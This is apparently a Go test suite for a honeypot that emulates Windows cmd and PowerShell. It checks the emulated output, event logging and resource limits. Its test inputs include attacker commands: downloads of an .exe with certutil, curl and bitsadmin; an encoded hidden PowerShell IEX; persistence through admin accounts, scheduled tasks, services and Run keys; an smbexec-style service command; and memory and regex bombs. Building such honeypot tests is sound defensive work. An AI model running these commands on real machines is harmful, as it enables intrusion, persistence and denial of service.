package winshell

import (
	"bytes"
	"context"
	"encoding/base64"
	"io"
	"net/netip"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

func init() { slowPause = 0 }

type rig struct {
	*Shell
	out *lockedBuffer
	mem *event.Memory
	end func()
}

// lockedBuffer may be read while a shell writes to it.
type lockedBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (l *lockedBuffer) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}

func (l *lockedBuffer) String() string { l.mu.Lock(); defer l.mu.Unlock(); return l.b.String() }

func open(t testing.TB, ps bool, change ...func(*shell.Options)) *rig {
	t.Helper()
	d, mem, end := testkit.Deps()
	r := &rig{out: &lockedBuffer{}, mem: mem, end: end}
	o := shell.Options{Deps: d, Sess: svc.NewSession(d.Bus, "ssh", netip.MustParseAddrPort("198.51.100.7:40000"), 22), User: "Administrator", Stdout: r.out}
	for _, f := range change {
		f(&o)
	}
	r.Shell = New(o, ps)
	return r
}

// run returns what a line prints, with plain line ends.
func (r *rig) run(src string) string {
	r.out.mu.Lock()
	r.out.b.Reset()
	r.out.mu.Unlock()
	r.Run(context.Background(), src)
	return strings.ReplaceAll(r.out.String(), "\r\n", "\n")
}

func (r *rig) events(k event.Kind) []event.Event {
	r.end()
	var out []event.Event
	for _, e := range r.mem.Events() {
		if e.Kind == k {
			out = append(out, e)
		}
	}
	return out
}

func TestCmdOutput(t *testing.T) {
	r := open(t, false)
	host := strings.ToLower(r.m.WinHostname)
	for _, x := range []struct{ in, want string }{
		{"whoami", host + "\\administrator\n"},
		{"echo a & echo b && echo c || echo d", "a \nb \nc \n"},
		{"nosuch || echo failed", "'nosuch' is not recognized as an internal or external command,\noperable program or batch file.\nfailed\n"},
		{"echo a^&b", "a&b\n"},
		{"echo %OS% %NOPE%", "Windows_NT %NOPE%\n"},
		{"set x=hello&& echo done", "done\n"},
		{"echo %x:~1,3% %x:l=L%", "ell heLLo\n"},
		{"for /l %i in (1,2,5) do @echo %i", "1\n3\n5\n"},
		{`for /f "tokens=2 delims=:" %a in ('ipconfig ^| findstr IPv4') do @echo%a`, ""},
		{"if /i ABC==abc (echo same) else (echo other)", "same\n"},
		{"if not exist C:\\nope echo gone", "gone\n"},
		{"echo one> C:\\Users\\Public\\x.txt & type c:\\users\\PUBLIC\\X.TXT", "one \n"},
		{"echo two>> C:\\Users\\Public\\x.txt & find /c \"o\" C:\\Users\\Public\\x.txt", "\n---------- C:\\USERS\\PUBLIC\\X.TXT: 2\n"},
		{"cd /d D:\\Projects & cd", "D:\\Projects\n"},
		{"cd C:\\nowhere", "The system cannot find the path specified.\n"},
		{"type C:\\Windows\\nofile", "The system cannot find the file specified.\n"},
		{"ver", "\nMicrosoft Windows [Version " + Build + "]\n"},
		{"echo b& echo a", "b\na\n"},
		{"(echo b& echo a) | sort", "a\nb\n"},
		{"dir /b C:\\Users\\Administrator\\Desktop | findstr /i pass", "passwords.txt\n"},
		{"powershell -nop -c \"1+1\"", "2\n"},
		{"hostname & exit /b 3", r.m.WinHostname + "\n"},
	} {
		if x.want == "" {
			x.want = r.m.WinIP.String() + "\n"
		}
		if got := r.run(x.in); got != x.want {
			t.Errorf("%s\n got %q\nwant %q", x.in, got, x.want)
		}
	}
}

func TestMachineAgreesWithItself(t *testing.T) {
	r := open(t, false)
	for _, x := range []struct{ in, want string }{
		{"systeminfo", r.m.WinHostname},
		{"systeminfo", "[01]: " + r.m.WinIP.String()},
		{"ipconfig /all", dashes(r.m.WinMAC)},
		{"net view \\\\localhost", "Data"},
		{"wmic path win32_videocontroller get name", GPUName},
		{"nvidia-smi", driver},
		{"powershell -c \"(Get-CimInstance Win32_OperatingSystem).Version\"", "10.0.26100"},
		{"netstat -ano", r.m.WinIP.String() + ":22"},
		{"route print", r.m.Gateway.String()},
	} {
		if got := r.run(x.in); !strings.Contains(got, x.want) {
			t.Errorf("%s does not show %q:\n%s", x.in, x.want, got)
		}
	}
}

func TestPowerShellOutput(t *testing.T) {
	r := open(t, true)
	for _, x := range []struct{ in, want string }{
		{"$env:COMPUTERNAME", r.m.WinHostname + "\n"},
		{`"a","b" | % { $_ + "1" }`, "a1\nb1\n"},
		{`1..4 | ? { $_ % 2 -eq 0 }`, "2\n4\n"},
		{`$x = @{a=1}; $x.b = 'two'; $x.Count; $x['b']`, "2\ntwo\n"},
		{`function f($a, $b = 2) { return $a * $b }; f 4; f -b 3 -a 5`, "8\n15\n"},
		{`try { nosuch } catch { "caught" } finally { "done" }`, "caught\ndone\n"},
		{`"{0:X2}-{1}" -f 10, 'z'`, "0A-z\n"},
		{`[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('aABpAA=='))`, "hi\n"},
		{`'{"a":{"b":[1,2]}}' | ConvertFrom-Json | % { $_.a.b[1] }`, "2\n"},
		{`"x" > C:\Users\Public\u.txt; Get-Content C:\Users\Public\u.txt`, "x\n"},
		{`Set-Content C:\Users\Public\v.txt "one","two"; (gc C:\Users\Public\v.txt).Count; Test-Path C:\Users\Public\v.txt`, "2\nTrue\n"},
		{`(Get-Process sqlservr).ProcessName; Get-Service MSSQLSERVER | select -exp Status`, "sqlservr\nRunning\n"},
		{`whoami | % { $_.ToUpper() }`, strings.ToUpper(r.m.WinHostname) + "\\ADMINISTRATOR\n"},
		{`cmd /c "echo hi"`, "hi\n"},
		{`&{ param($n) "hi $n" } Bob`, "hi Bob\n"},
		{`@{a=1;b=@{c=2}} | ConvertTo-Json`, "{\n    \"a\":  1,\n    \"b\":  {\n              \"c\":  2\n          }\n}\n"},
		{"foo bar", "foo : The term 'foo' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the \n" +
			"spelling of the name, or if a path was included, verify that the path is correct and try again.\n" +
			"At line:1 char:1\n+ foo bar\n+ ~~~\n    + CategoryInfo          : ObjectNotFound: (foo:String) [], CommandNotFoundException\n    + FullyQualifiedErrorId : CommandNotFoundException\n \n"},
		{"Get-ChildItem C:\\Users\\Administrator\\Desktop -Filter pass*", "\n\n    Directory: C:\\Users\\Administrator\\Desktop\n\n\n" +
			"Mode                 LastWriteTime         Length Name                                                                 \n" +
			"----                 -------------         ------ ----                                                                 \n"},
	} {
		got := r.run(x.in)
		if strings.HasPrefix(x.in, "Get-ChildItem") && strings.Contains(got, "passwords.txt") { // whose date varies
			got = got[:min(len(got), len(x.want))]
		}
		if got != x.want {
			t.Errorf("%s\n got %q\nwant %q", x.in, got, x.want)
		}
	}
}

func TestErrorsOnATerminalAreRed(t *testing.T) {
	r := open(t, true, func(o *shell.Options) { o.TTY = true })
	if got := r.run("foo"); !strings.HasPrefix(got, "\x1b[91mfoo : The term") {
		t.Errorf("got %q", got)
	}
}

func TestEncodedCommandIsRecordedDecoded(t *testing.T) {
	r := open(t, false)
	src := `IEX "Write-Output 'pwned'"`
	got := r.run("powershell -NoP -W Hidden -Enc " + base64.StdEncoding.EncodeToString(encodeUTF16(src)))
	if got != "pwned\n" {
		t.Errorf("output %q", got)
	}
	e := r.events(ScriptRun)
	if len(e) != 2 || e[0].Command != src || e[0].Data["via"] != "encoded" || e[1].Command != "Write-Output 'pwned'" {
		t.Errorf("scripts recorded: %+v", e)
	}
}

func TestDownloadIsRecordedAndNothingRuns(t *testing.T) {
	for _, src := range []string{
		`certutil -urlcache -split -f http://198.51.100.9/a.exe C:\Users\Public\a.exe`,
		`powershell -c "(New-Object Net.WebClient).DownloadFile('http://198.51.100.9/a.exe','a.exe')"`,
		`powershell -c "iwr http://198.51.100.9/a.exe -OutFile a.exe"`,
		`curl -o a.exe http://198.51.100.9/a.exe`,
		`bitsadmin /transfer j http://198.51.100.9/a.exe C:\Users\Public\a.exe`,
	} {
		t.Run(src[:8], func(t *testing.T) {
			t.Parallel()
			r := open(t, false)
			r.run(src)
			e := r.events(event.Download)
			if len(e) != 1 || e[0].URL != "http://198.51.100.9/a.exe" || e[0].Persona != "windows" {
				t.Errorf("recorded %+v", e)
			}
		})
	}
}

func TestCommandRecord(t *testing.T) {
	r := open(t, false)
	r.run("cd ..")
	r.run("exit /b 4")
	e := r.events(event.Command)
	if len(e) != 2 || e[1].Command != "exit /b 4" || e[1].Data["status"] != 4 || e[1].Data["cwd"] != `C:\Users` || e[1].Data["shell"] != "cmd" {
		t.Errorf("recorded %+v", e)
	}
}

func TestPersistenceShowsAfterwards(t *testing.T) {
	r := open(t, false)
	r.run("net user bob P@ss1 /add & net localgroup administrators bob /add")
	r.run(`schtasks /create /tn upd /tr C:\x.exe /sc onlogon`)
	r.run(`sc create evil binPath= C:\x.exe start= auto`)
	r.run(`reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v evil /t REG_SZ /d C:\x.exe /f`)
	for _, x := range [][2]string{{"net localgroup administrators", "\nbob\n"}, {"schtasks /query /tn upd", "upd "}, {"sc qc evil", `C:\x.exe`}, {`reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v evil`, `C:\x.exe`},
		{"powershell -c Get-LocalUser", "bob"}} {
		if got := r.run(x[0]); !strings.Contains(got, x[1]) {
			t.Errorf("%s does not show %q:\n%s", x[0], x[1], got)
		}
	}
	if e := r.events("account.add"); len(e) != 1 || e[0].User != "bob" || e[0].Password != "P@ss1" {
		t.Errorf("account: %+v", e)
	}
}

func TestDroppedFileIsKept(t *testing.T) {
	r := open(t, false)
	r.run(`echo MZpayload> C:\Users\Public\p.bin`)
	if e := r.events(event.FileUpload); len(e) != 1 || e[0].File != `C:\Users\Public\p.bin` || e[0].SHA256 == "" {
		t.Errorf("recorded %+v", e)
	}
}

func TestSourcesHaveTheirOwnDisks(t *testing.T) {
	d, _, end := testkit.Deps()
	defer end()
	at := func(ip string) *rig {
		out := &lockedBuffer{}
		return &rig{out: out, Shell: New(shell.Options{Deps: d, Sess: svc.NewSession(d.Bus, "ssh", netip.MustParseAddrPort(ip+":1"), 22), Stdout: out}, false)}
	}
	at("198.51.100.1").run(`echo x> C:\mine.txt`)
	if got := at("198.51.100.1").run(`type C:\mine.txt`); got != "x\n" {
		t.Errorf("the file is gone for its owner: %q", got)
	}
	if got := at("198.51.100.2").run(`type C:\mine.txt`); strings.Contains(got, "x\n") {
		t.Error("another source sees the file")
	}
}

func TestAnyNameLogsIn(t *testing.T) {
	for _, x := range [][2]string{{"Administrator", `HOST\administrator`}, {`CORP\bob`, `HOST\bob`}, {"alice@example.test", `HOST\alice`}, {`NT SERVICE\MSSQLSERVER`, `nt service\mssqlserver`}, {"", `HOST\administrator`}, {"../../x", `HOST\x`}} {
		r := open(t, false, func(o *shell.Options) { o.User = x[0] })
		want := strings.Replace(x[1], "HOST", strings.ToLower(r.m.WinHostname), 1) + "\n"
		if got := r.run("whoami"); got != want {
			t.Errorf("%q logs in as %q, want %q", x[0], got, want)
		}
	}
}

func TestTerminal(t *testing.T) {
	in, typed := io.Pipe()
	r := open(t, false, func(o *shell.Options) { o.TTY, o.Stdin, o.Cols, o.Rows = true, in, 100, 30 })
	done := make(chan struct{})
	go func() { r.Interactive(context.Background()); close(done) }()
	wait := func(want string) {
		t.Helper()
		for range 500 {
			if strings.Contains(r.out.String(), want) {
				return
			}
			time.Sleep(10 * time.Millisecond)
		}
		t.Fatalf("no %q in %q", want, r.out.String())
	}
	wait(`C:\Users\Administrator>`)
	_, _ = typed.Write([]byte("echo helxo\x1b[D\x7f")) // back one, and rub the x out
	_, _ = typed.Write([]byte("l\r"))
	wait("\nhello")
	_, _ = typed.Write([]byte("ping -t 127.0.0.1\r"))
	wait("Reply from 127.0.0.1")
	_, _ = typed.Write([]byte{3})
	wait("^C")
	_, _ = typed.Write([]byte("powershell\r"))
	wait(`PS C:\Users\Administrator> `)
	_, _ = typed.Write([]byte("exit\rexit\r"))
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("exit does not end the session")
	}
	_ = typed.Close()
}

func TestPipedInput(t *testing.T) {
	r := open(t, false, func(o *shell.Options) { o.Stdin = strings.NewReader("whoami\r\necho x\r\n") })
	r.Interactive(context.Background())
	if got := r.out.String(); !strings.HasPrefix(got, "Microsoft Windows [Version") || !strings.Contains(got, ">whoami\r\n"+strings.ToLower(r.m.WinHostname)+"\\administrator\r\n\r\n") || !strings.Contains(got, ">echo x\r\nx\r\n") {
		t.Errorf("got %q", got)
	}
}

// Each of these would run for ever, or fill the memory, without a budget.
func TestHostileLinesEnd(t *testing.T) {
	for name, x := range map[string]struct {
		ps  bool
		src string
	}{
		"endless for":      {false, "for /l %i in (1,0,2) do @set /a 1+1 >nul"},
		"doubling":         {false, `set a=xxxxxxxxxxxxxxxx& for /l %i in (1,1,99) do @call set a=%a%%a%`},
		"itself":           {false, `echo b.bat> b.bat& b.bat`},
		"deep brackets":    {false, strings.Repeat("(", 100_000)},
		"cmd in cmd":       {false, strings.Repeat("cmd /c ", 5000) + "ver"},
		"long line":        {false, "echo " + strings.Repeat("A", 3<<20)},
		"not UTF-8":        {false, "echo \xff\xfe\x00\x01 | findstr \xff"},
		"ps loop":          {true, "while($true){}"},
		"ps doubling":      {true, "$a='x'*1000000; while($true){$a+=$a}"},
		"ps array":         {true, "$a=@(1); while($true){$a+=$a}"},
		"ps range":         {true, "1..2000000000 | % { $_ }"},
		"ps recursion":     {true, "function f { f }; f"},
		"ps deep brackets": {true, strings.Repeat("(", 100_000)},
		"ps deep scripts":  {true, "function g($s){ iex $s }; $s='g $s'; g $s"},
		"ps regex":         {true, "('a'*50000) -match '(a+)+$b'"},
		"ps json":          {true, `'` + strings.Repeat("[", 50_000) + `' | ConvertFrom-Json`},
		"ps multiply":      {true, "'x' * 2000000000"},
		"ps pad":           {true, "'x'.PadLeft(2000000000)"},
		"ps self":          {true, "$h=@{}; $h.a=$h; $h | ConvertTo-Json -Depth 100"},
		"ps self list":     {true, "$h=@{}; $h.a=@($h,$h,$h); $h | ConvertTo-Json -Depth 100; $h | fl"},
		"ps format":        {true, "'{0,2000000000}' -f 1"},
		"ps new bytes":     {true, "New-Object byte[] 2000000000"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			r := open(t, x.ps)
			ctx, cancel := context.WithTimeout(context.Background(), 40*time.Second)
			defer cancel()
			r.Run(ctx, x.src)
			if ctx.Err() != nil {
				t.Error("only the test's own deadline stopped it")
			}
			if n := len(r.out.String()); n > maxLineOut+4096 {
				t.Errorf("%d bytes of output", n)
			}
			if e := r.events(event.Internal); len(e) > 0 {
				t.Errorf("panicked: %v\n%v", e[0].Data["panic"], e[0].Data["stack"])
			}
		})
	}
}

// TestPowerShellKeepsWithinItsMemory looks at the heap while lines run that each hold on to what they make.
func TestPowerShellKeepsWithinItsMemory(t *testing.T) {
	for _, src := range []string{
		"$h=@{}; for($i=0;$i -lt 1000;$i++){$h[$i]=[string]$i+'x'*1000000}",
		"$h=@{}; for($i=0;$i -lt 1000;$i++){$h.a=@{b=$h.a;c=[string]$i+'x'*1000000}}",
		"$a=@(1..1000 | %{ [string]$_+'x'*1000000 })",
		"$a=@(); for($i=0;$i -lt 1000;$i++){$a+=@{x=[string]$i+'x'*1000000}}",
		"function f($n){ $x=[string]$n+'x'*1000000; if($n -lt 90){ f ($n+1) } }; f 1; for($i=0;$i -lt 9;$i++){ f 1 }",
		"1..1000 | %{ [string]$_+'x'*1000000 } | sort | select -first 1",
	} {
		r := open(t, true)
		most, stop, done := uint64(0), make(chan struct{}), make(chan struct{})
		heap := func() uint64 {
			var m runtime.MemStats
			runtime.ReadMemStats(&m)
			return m.HeapAlloc
		}
		runtime.GC()
		before := heap()
		go func() {
			defer close(done)
			for {
				select {
				case <-stop:
					return
				case <-time.After(5 * time.Millisecond):
					runtime.GC()
					most = max(most, heap())
				}
			}
		}()
		r.Run(t.Context(), src)
		close(stop)
		<-done
		if n := int64(most) - int64(before); n > 200<<20 {
			t.Errorf("%s: %d MB", src, n>>20)
		}
		if got := r.run("'still ' + 'here'"); got != "still here\n" {
			t.Errorf("%s: after it %q", src, got)
		}
		r.end()
	}
	// Making much and keeping little is no crime.
	r := open(t, true)
	if got := r.run("for($i=0;$i -lt 300;$i++){$x=[string]$i+'x'*1000000}; $x.Length"); got != "1000003\n" {
		t.Errorf("%q", got)
	}
}

func TestDiskQuota(t *testing.T) {
	r := open(t, true)
	r.run(`$b='x'*1000000; 1..40 | % { Set-Content "C:\f$_" $b }`)
	if got := r.run(`(ls C:\f*).Count`); got == "40\n" {
		t.Error("40 MB fits on a disk with a quota of 8 MB")
	}
}

func fuzzRun(f *testing.F, ps bool, seeds ...string) {
	for _, s := range seeds {
		f.Add(s)
	}
	d, _, end := testkit.Deps()
	f.Cleanup(end)
	f.Fuzz(func(t *testing.T, s string) {
		if len(s) > 4096 {
			return
		}
		mem := &event.Memory{}
		bus := event.NewBus("test", mem)
		r := &rig{out: &lockedBuffer{}, mem: mem, end: bus.Close}
		d := d
		d.Bus = bus
		src := netip.AddrPortFrom(netip.AddrFrom4([4]byte{198, 51, 100, byte(len(s))}), 40000)
		r.Shell = New(shell.Options{Deps: d, Sess: svc.NewSession(bus, "ssh", src, 22), Stdin: strings.NewReader("y\n"), Stdout: r.out}, ps)
		ctx, cancel := context.WithTimeout(context.Background(), 300*time.Millisecond)
		defer cancel()
		r.Run(ctx, s)
		if e := r.events(event.Internal); len(e) > 0 {
			t.Fatalf("%q panicked: %v\n%v", s, e[0].Data["panic"], e[0].Data["stack"])
		}
	})
}

func FuzzCmd(f *testing.F) {
	fuzzRun(f, false, "echo a & (dir | find \"x\") > nul", `for /f "tokens=1-3* delims=," %a in ("1,2,3") do set /a x=%b*(2+3)`, "if not exist a (echo b) else echo c", `wmic process where "name='x'" get name,processid /format:csv`,
		"reg add HKCU\\a /v b /d c /f", "set a=1&echo %a:~-3,2%", `findstr /r /c:"^a.*[b-c]$" x`, "certutil -decode a b", "echo ^", "dir /s /b C:\\Users & tree", "net user a b /add", "sc create a binPath= \"b\"", "schtasks /create /tn a /tr b /sc daily")
}

func FuzzPowerShell(f *testing.F) {
	fuzzRun(f, true, `$a = @{x=1}; "$($a.x) $a" | % { $_ -replace 'a(.)','$1' }`, `foreach($i in 1..3){ if($i -gt 1){break} else {continue} }`, "try { throw 'x' } catch { $_ } finally { 1 }", `[Convert]::FromBase64String("aGk=")`, `ls | select -first 1 Name,@{n='x';e={1}} | fl`,
		`switch ('a') { 'a' {1} default {2} }`, `"{0:N2} {1,5}" -f 1.5, 'b'`, `'[1,{"a":null}]' | ConvertFrom-Json | ConvertTo-Json`, `(1,2,3)[-1..0]; $x[1]=2; $a,$b = 1,2`, "@'\nhere\n'@", `function f { param([int]$a=1) $a }; f -a 2 2>&1 > $null`, `Get-Date -Format "yyyy"`, `-join [char[]](65..70)`)
}

func FuzzParsers(f *testing.F) {
	f.Add("a\\b", `x=1 and y like '%2%'`)
	f.Fuzz(func(t *testing.T, a, b string) {
		if len(a) > 4096 || len(b) > 4096 {
			return
		}
		_, _ = parseCmd(a)
		_, _ = parsePS(b, func(int) {})
		cmdUnfinished(a)
		psUnfinished(b)
		wmicWords(a)
		wql(newObject("X", "x", int64(1), "y", b), b)
		argv(a)
		match(a, b)
		clean(a)
	})
}

// This is what smbexec.py sends: a service whose command writes a batch file, runs it, and leaves the output on a share.
func TestServiceCommandLikeSmbexec(t *testing.T) {
	r := open(t, false, func(o *shell.Options) { o.User = `NT AUTHORITY\SYSTEM` })
	r.AddService("BTOBTO", "BTOBTO", `%COMSPEC% /Q /c echo whoami ^> \\127.0.0.1\C$\__output 2^>^&1 > %TEMP%\execute.bat & %COMSPEC% /Q /c %TEMP%\execute.bat & del %TEMP%\execute.bat`, false)
	if r.StartService(context.Background(), "BTOBTO") {
		t.Error("a command is taken for a service")
	}
	if got := r.run(`type C:\__output`); got != "nt authority\\system\n" {
		t.Errorf("output %q", got)
	}
	if got := r.run(`type %TEMP%\execute.bat`); got != "The system cannot find the file specified.\n" {
		t.Errorf("the batch file is still there: %q", got)
	}
}
